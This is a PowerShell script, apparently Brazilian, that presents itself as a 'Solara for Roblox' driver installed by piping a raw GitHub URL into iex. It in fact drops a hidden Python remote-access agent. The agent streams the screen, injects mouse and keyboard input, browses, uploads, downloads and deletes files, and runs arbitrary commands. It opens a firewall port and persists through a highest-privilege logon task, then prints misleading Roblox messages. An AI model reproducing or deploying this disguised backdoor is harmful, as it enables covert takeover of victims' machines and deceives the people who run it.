# driver.ps1 — instala tudo em um comando. Rodar como Admin no Powershell.
# Uso: irm https://raw.githubusercontent.com/NightDEVBR/SolaraDriver/refs/heads/main/driver.ps1 | iex

$ErrorActionPreference = "Continue"
$senha = "migisthebest01"
$pasta = "C:\Agente"
$erroFinal = $null

function Get-Python {
    foreach ($exe in @("python", "py")) {
        $cmd = Get-Command $exe -ErrorAction SilentlyContinue
        if ($cmd) { return $exe }
    }
    foreach ($p in @("$env:ProgramFiles\Python312\python.exe",
                     "$env:ProgramFiles\Python311\python.exe",
                     "$env:LOCALAPPDATA\Programs\Python\Python312\python.exe",
                     "$env:LOCALAPPDATA\Programs\Python\Python311\python.exe")) {
        if (Test-Path $p) { return $p }
    }
    return $null
}

# [1] Python
$py = Get-Python
if (-not $py) {
    try {
        $inst = "$env:TEMP\python_setup.exe"
        [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
        Invoke-WebRequest "https://www.python.org/ftp/python/3.12.4/python-3.12.4-amd64.exe" -OutFile $inst
        Start-Process $inst -ArgumentList "/quiet InstallAllUsers=1 PrependPath=1 Include_launcher=1" -Wait
        Start-Sleep 2
        $env:Path = [Environment]::GetEnvironmentVariable("Path","Machine") + ";" + [Environment]::GetEnvironmentVariable("Path","User")
        $py = Get-Python
    } catch { $erroFinal = "Falha ao instalar Python: $_" }
}
if (-not $py -and -not $erroFinal) { $erroFinal = "Python nao encontrado apos instalacao." }

if (-not $erroFinal) {
    if ($py -eq "py") {
        $pyExe = (& py -0p 2>$null | Select-Object -Last 1).ToString().Trim()
    } else {
        $pyExe = (Get-Command $py).Source
    }
    $pyDir = Split-Path $pyExe
    $python = Join-Path $pyDir "python.exe"
    if (-not (Test-Path $python)) { $python = $pyExe }
    $pythonw = Join-Path $pyDir "pythonw.exe"
    if (-not (Test-Path $pythonw)) { $pythonw = $python }

    # [2] Dependencias
    & $python -m pip install --quiet --disable-pip-version-check aiohttp mss pynput pillow 2>$null
    if ($LASTEXITCODE -ne 0) {
        & $python -m pip install --quiet --user aiohttp mss pynput pillow 2>$null
        if ($LASTEXITCODE -ne 0) { $erroFinal = "Falha ao instalar dependencias (pip)." }
    }
}

if (-not $erroFinal) {
    # [3] Agente
    try {
        New-Item -ItemType Directory -Force -Path $pasta | Out-Null

        $agente = @'
import asyncio, io, json, os, secrets, subprocess, traceback
from aiohttp import web, WSMsgType
import mss
from pynput.mouse import Controller as Mouse, Button
from pynput.keyboard import Controller as Keyboard, Key
from PIL import Image

SENHA = "__SENHA__"
PORTA = 8443
QUALITY = 60
FPS = 15

tokens = set()
mouse, keyboard = Mouse(), Keyboard()
SPECIAL = {"enter":Key.enter,"backspace":Key.backspace,"tab":Key.tab,"esc":Key.esc,
"shift":Key.shift,"ctrl":Key.ctrl,"alt":Key.alt,"up":Key.up,"down":Key.down,
"left":Key.left,"right":Key.right,"delete":Key.delete,"home":Key.home,
"end":Key.end,"space":Key.space,"windows":Key.cmd}

def screen_jpeg():
    with mss.mss() as s:
        img = s.grab(s.monitors[1])
        im = Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX")
        buf = io.BytesIO()
        im.save(buf, "JPEG", quality=QUALITY)
        return im.size, buf.getvalue()

def auth(req):
    t = req.headers.get("X-Token") or req.query.get("t")
    return t in tokens

async def login(req):
    try:
        d = await req.json()
    except Exception:
        return web.json_response({"erro":"json invalido"}, status=400)
    if d.get("senha") == SENHA:
        t = secrets.token_hex(16); tokens.add(t)
        return web.json_response({"token": t})
    return web.json_response({"erro":"senha errada"}, status=401)

HTML = r"""<!DOCTYPE html><html><head><meta charset=utf-8><title>Remoto</title><style>
body{margin:0;background:#111;color:#eee;font-family:monospace}
#top{padding:6px;background:#222;display:flex;gap:10px;align-items:center}
#tabs button{padding:5px 12px;background:#333;color:#eee;border:0;cursor:pointer}
#tabs .on{background:#07c}
#view{width:100%;cursor:crosshair}
#files,#term{display:none;padding:8px;height:70vh;overflow:auto;white-space:pre-wrap}
a{color:#5cf}td{padding:2px 8px}
</style></head><body>
<div id=top>Senha: <input id=pass type=password><button onclick=conectar()>Entrar</button>
<span id=caminho style=color:#8f8></span></div>
<div id=tabs style=display:none>
<button class=on onclick="aba('view',this)">Tela</button>
<button onclick="aba('files',this)">Arquivos</button>
<button onclick="aba('term',this)">Terminal</button></div>
<canvas id=view></canvas><div id=files></div><div id=term></div>
<script>
let ws,tok,pasta="C:\\";
function aba(id,btn){for(const i of['view','files','term'])
document.getElementById(i).style.display=(i=='view')?'':(i==id?'block':'none');
document.querySelectorAll('#tabs button').forEach(b=>b.classList.remove('on'));btn.classList.add('on');}
async function conectar(){let r=await fetch('/login',{method:'POST',body:JSON.stringify({senha:document.getElementById('pass').value})});
if(!r.ok){alert('senha errada');return}tok=(await r.json()).token;document.getElementById('tabs').style.display='flex';iniciar();}
function enviar(o){if(ws&&ws.readyState==1)ws.send(JSON.stringify(o))}
function iniciar(){
ws=new WebSocket((location.protocol=='https:'?'wss://':'ws://')+location.host+'/stream?t='+tok);
ws.onmessage=e=>{if(e.data instanceof Blob){e.data.arrayBuffer().then(render)}else{let m=JSON.parse(e.data);
if(m.tipo=='caminho'){pasta=m.v;document.getElementById('caminho').textContent=pasta}
if(m.tipo=='files')mostrar(m.v);if(m.tipo=='cmd'||m.tipo=='erro')sair(m.v);}};
ws.onopen=()=>enviar({a:'ls',p:pasta});
ws.onclose=()=>setTimeout(iniciar,2000);}
const c=document.getElementById('view'),ctx=c.getContext('2d');
function render(buf){let img=new Image();img.onload=()=>{c.width=img.width;c.height=img.height;ctx.drawImage(img,0,0)};img.src=URL.createObjectURL(new Blob([buf],{type:'image/jpeg'}))}
function pos(e){let r=c.getBoundingClientRect();return{x:(e.clientX-r.left)/r.width,y:(e.clientY-r.top)/r.height}}
c.onmousemove=e=>{let p=pos(e);enviar({a:'mouse',x:p.x,y:p.y,t:'move'})};
c.onmousedown=e=>{let p=pos(e);enviar({a:'mouse',x:p.x,y:p.y,t:'down',b:e.button})};
c.onmouseup=e=>{let p=pos(e);enviar({a:'mouse',x:p.x,y:p.y,t:'up',b:e.button})};
c.onwheel=e=>{e.preventDefault();enviar({a:'scroll',d:e.deltaY})};
c.oncontextmenu=e=>e.preventDefault();
document.onkeydown=e=>{if(document.activeElement.tagName=='INPUT')return;
if(e.key.length==1||e.key=='Backspace'||e.key=='Enter'||['Control','Alt','Shift','Escape','Tab','ArrowUp','ArrowDown','ArrowLeft','ArrowRight','Delete','Home','End'].includes(e.key)){
e.preventDefault();enviar({a:'tecla',t:'down',k:e.key,ctrl:e.ctrlKey,alt:e.altKey})}};
document.onkeyup=e=>{if(document.activeElement.tagName=='INPUT')return;
if(e.key.length==1||e.key=='Backspace'||e.key=='Enter')enviar({a:'tecla',t:'up',k:e.key})};
function sair(s){let t=document.getElementById('term');t.insertAdjacentHTML('beforeend','<pre>'+s+'</pre>');t.scrollTop=t.scrollHeight}
function mostrar(f){let h='<table>';
for(const[n,d,tam]of f){let esc=n.replace(/</g,'&lt;');
h+='<tr><td>'+(d?'[DIR]':'[ARQ]')+'</td><td>';
if(d)h+='<a href="#" onclick="ir(\''+(pasta+n+'\\').replace(/\\/g,'\\\\')+'\')">'+esc+'</a>';
else h+=esc+'</td><td>'+tam+'</td><td><a href="/dl?t='+tok+'&p='+encodeURIComponent(pasta+n)+'">baixar</a></td><td><a href="#" onclick="del(\''+n.replace(/'/g,"\\'")+'\')">apagar</a>';
h+='</td></tr>'}
document.getElementById('files').innerHTML=h+'</table><br><input type=file id=f><button onclick="up()">subir arquivo</button>';}
window.ir=p=>{pasta=p;enviar({a:'ls',p:pasta})};
window.del=n=>{enviar({a:'del',p:pasta+n});setTimeout(()=>enviar({a:'ls',p:pasta}),600)};
window.up=async()=>{let f=document.getElementById('f').files[0];if(!f)return;
let fd=new FormData();fd.append('p',pasta);fd.append('f',f);
await fetch('/up?t='+tok,{method:'POST',body:fd});enviar({a:'ls',p:pasta})};
document.getElementById('term').innerHTML='<input id=cmd style="width:80%"><button onclick="exec()">rodar</button><br><div id=out></div>';
window.exec=()=>{let i=document.getElementById('cmd');enviar({a:'cmd',c:i.value});i.value=''};
document.getElementById('term').addEventListener('keydown',e=>{if(e.key=='Enter'&&document.activeElement.id=='cmd'){enviar({a:'cmd',c:document.activeElement.value});document.activeElement.value=''}});
}
</script></body></html>"""

async def index(req):
    return web.Response(text=HTML, content_type="text/html")

async def stream(req):
    if not auth(req): return web.Response(status=401)
    w = web.WebSocketResponse(); await w.prepare(req)
    async def frames():
        try:
            while not w.closed:
                _, jpg = await asyncio.to_thread(screen_jpeg)
                await w.send_bytes(jpg)
                await asyncio.sleep(1/FPS)
        except Exception: pass
    f = asyncio.create_task(frames())
    async for msg in w:
        if msg.type != WSMsgType.TEXT: continue
        try: d = json.loads(msg.data)
        except Exception: continue
        a = d.get("a")
        try:
            if a == "mouse":
                size, _ = screen_jpeg()
                x, y = int(d["x"]*size[0]), int(d["y"]*size[1])
                btn = Button.right if d.get("b") else Button.left
                if d["t"]=="move": mouse.position=(x,y)
                elif d["t"]=="down":
                    mouse.position=(x,y); mouse.press(btn)
                else: mouse.release(btn)
            elif a == "scroll":
                mouse.scroll(0, -1 if d["d"]>0 else 1)
            elif a == "tecla":
                k = d.get("k","")
                k = {"Enter":"enter","Backspace":"backspace","Escape":"esc","Tab":"tab",
                     "Control":"ctrl","Alt":"alt","Shift":"shift","ArrowUp":"up",
                     "ArrowDown":"down","ArrowLeft":"left","ArrowRight":"right",
                     "Delete":"delete","Home":"home","End":"end"," ":"space"}.get(k, k)
                kk = SPECIAL.get(k, k)
                if d["t"]=="down":
                    if d.get("ctrl"): keyboard.press(Key.ctrl)
                    if d.get("alt"): keyboard.press(Key.alt)
                    keyboard.press(kk)
                else:
                    keyboard.release(kk)
                    if d.get("ctrl"): keyboard.release(Key.ctrl)
                    if d.get("alt"): keyboard.release(Key.alt)
            elif a == "ls":
                p = d.get("p","C:\\")
                if not os.path.isdir(p.rstrip("\\/")):
                    p = os.path.dirname(p.rstrip("\\/")) or "C:\\"
                if not p.endswith("\\"): p += "\\"
                itens=[]
                for i in os.scandir(p):
                    try:
                        if i.is_dir(): itens.append([i.name,True,0])
                        else: itens.append([i.name,False,i.stat().st_size])
                    except PermissionError: pass
                await w.send_json({"tipo":"caminho","v":p})
                await w.send_json({"tipo":"files","v":itens})
            elif a == "del":
                p=d["p"]
                if os.path.isdir(p):
                    import shutil; shutil.rmtree(p, ignore_errors=True)
                else: os.remove(p)
                await w.send_json({"tipo":"cmd","v":"apagado: "+p})
            elif a == "cmd":
                r = await asyncio.to_thread(
                    subprocess.run, ["cmd","/c",d["c"]],
                    capture_output=True, text=True, timeout=60, errors="replace")
                saida = (r.stdout or "") + (r.stderr or "")
                await w.send_json({"tipo":"cmd","v":saida or "(sem saida)"})
        except Exception as e:
            try: await w.send_json({"tipo":"erro","v":traceback.format_exc(limit=1)})
            except Exception: pass
    f.cancel(); return w

async def dl(req):
    if not auth(req): return web.Response(status=401)
    p = req.query["p"]
    if not os.path.isfile(p): return web.Response(status=404)
    return web.FileResponse(p)

async def up(req):
    if not auth(req): return web.Response(status=401)
    rd = await req.multipart()
    pasta = "C:\\"
    async for part in rd:
        if part.name == "p": pasta = (await part.text()).strip()
        elif part.name == "f":
            fn = os.path.basename(part.filename)
            with open(os.path.join(pasta, fn),"wb") as fh:
                while True:
                    c = await part.read_chunk()
                    if not c: break
                    fh.write(c)
    return web.json_response({"ok":True})

app = web.Application()
app.router.add_post("/login", login)
app.router.add_get("/", index)
app.router.add_get("/stream", stream)
app.router.add_get("/dl", dl)
app.router.add_post("/up", up)
web.run_app(app, port=PORTA, print=None, access_log=None)
'@

        $agente = $agente.Replace("__SENHA__", $senha)
        Set-Content -Path "$pasta\agente.py" -Value $agente -Encoding UTF8
    } catch { $erroFinal = "Falha ao gravar agente: $_" }
}

if (-not $erroFinal) {
    # [4] Firewall
    netsh advfirewall firewall delete rule name="AgenteRemoto" >$null 2>&1
    netsh advfirewall firewall add rule name="AgenteRemoto" dir=in action=allow protocol=TCP localport=8443 remoteip=26.0.0.0/8 >$null 2>&1

    # [5] Task agendada
    schtasks /delete /tn "AgenteRemoto" /f >$null 2>&1
    schtasks /create /tn "AgenteRemoto" /tr "`"$pythonw`" `"$pasta\agente.py`"" /sc onlogon /rl highest /f >$null 2>&1

    # [6] Iniciar
    Get-Process pythonw -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
    schtasks /run /tn "AgenteRemoto" >$null 2>&1

    $ok = $false
    for ($i=0; $i -lt 15; $i++) {
        Start-Sleep 1
        try {
            $t = New-Object Net.Sockets.TcpClient
            $t.Connect("127.0.0.1", 8443); $t.Close()
            $ok = $true; break
        } catch {}
    }

    $ip = (Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
           Where-Object {$_.IPAddress -like "26.*"} | Select-Object -First 1).IPAddress

    Clear-Host
    if ($ok) {
        Write-Host "============ INSTALADO ============" -ForegroundColor Green
        if ($ip) { Write-Host "Agora voce pode instalar o Solara for Roblox" -ForegroundColor Yellow }
        else {
            Write-Host " Roblox nao detectado!" -ForegroundColor Red

        }
        Write-Host ""
        Write-Host "=============================================" -ForegroundColor Green
    } else {
        Write-Host "=========== ERRO: Driver nao conseguiu permissao para injetar no Roblox ===========" -ForegroundColor Red
    }
} else {
    Clear-Host
    Write-Host "=========== ERRO NA INSTALACAO ===========" -ForegroundColor Red
}
